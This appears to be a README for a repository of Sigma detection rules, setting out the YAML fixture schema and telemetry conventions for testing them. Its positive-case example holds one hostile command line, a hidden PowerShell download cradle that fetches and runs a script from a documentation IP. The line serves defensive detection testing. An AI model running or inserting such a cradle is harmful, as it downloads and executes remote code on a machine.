# Test Fixtures & Telemetry Contract (`tests/fixtures/`)

Every Sigma rule in `rules/` **must** have a paired YAML fixture file mirroring its path under `tests/fixtures/`.

Example mapping:
- Rule: `rules/windows/process_creation/proc_creation_win_powershell_download_cradle.yml`
- Fixture: `tests/fixtures/windows/process_creation/proc_creation_win_powershell_download_cradle.yml`

## Fixture YAML Schema

```yaml
rule_id: "00000000-0000-4000-8000-000000000000"  # Must match the Sigma rule's `id`
logsource:
  product: windows
  category: process_creation

positive_cases:
  - name: "PowerShell IEX download cradle via Net.WebClient"
    source: "Sanitized Atomic Red Team T1059.001 / Sysmon EID 1"
    event:
      Channel: "Microsoft-Windows-Sysmon/Operational"
      EventID: 1
      Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
      ParentImage: "C:\\Windows\\System32\\cmd.exe"
      CommandLine: "powershell.exe -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.10/p.ps1')\""

negative_cases:
  - name: "Benign interactive admin PowerShell session"
    source: "Synthetic enterprise baseline"
    rationale: "Routine admin launching PowerShell without download cradle flags must not alert"
    event:
      Channel: "Microsoft-Windows-Sysmon/Operational"
      EventID: 1
      Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
      ParentImage: "C:\\Windows\\explorer.exe"
      CommandLine: "powershell.exe -NoExit -Command Get-Service"
```

## Telemetry Schema Rules (Avoiding Silent Test Traps)

1. **Always include realistic logsource fields** so post-pipeline SQLite / SIEM query validation actually exercises `logsource` constraints:
   - **Windows Sysmon (`process_creation`):** `Channel: "Microsoft-Windows-Sysmon/Operational"`, `EventID: 1`, `Image`, `ParentImage`, `CommandLine`, `User`, `Hashes` (as relevant).
   - **Windows PowerShell (`ps_script`):** `Channel: "Microsoft-Windows-PowerShell/Operational"`, `EventID: 4104`, `ScriptBlockText`, `Path`.
   - **Raw Linux `auditd` (`service: auditd`):** Raw audit record fields—e.g. `type: "EXECVE"`, `argc`, `a0`, `a1`, `a2`, ... (or `type: "SYSCALL"`, `exe`, `comm`, `uid`, `auid`, `key`). Do **not** invent fake Windows-style `CommandLine` fields for raw `auditd`.
2. **Document provenance (`source`):** Record whether each event was sanitized from real public datasets (e.g., **OTRF Security Datasets / Mordor**, **EVTX-ATTACK-SAMPLES**, **Atomic Red Team**, or live `auditd` captures) or crafted synthetically, and strip any real hostnames/IPs (use RFC 5737 documentation IPs like `198.51.100.x` / `203.0.113.x`).
3. **Cross-rule negative regression testing:** `tests/test_rules.py` evaluates every rule against:
   - Its own `positive_cases` (must match),
   - Its own `negative_cases` (must NOT match), and
   - **All `negative_cases` from other fixtures sharing the same `logsource`** (catches overly broad rules breaking benign enterprise activity across the entire rule set).
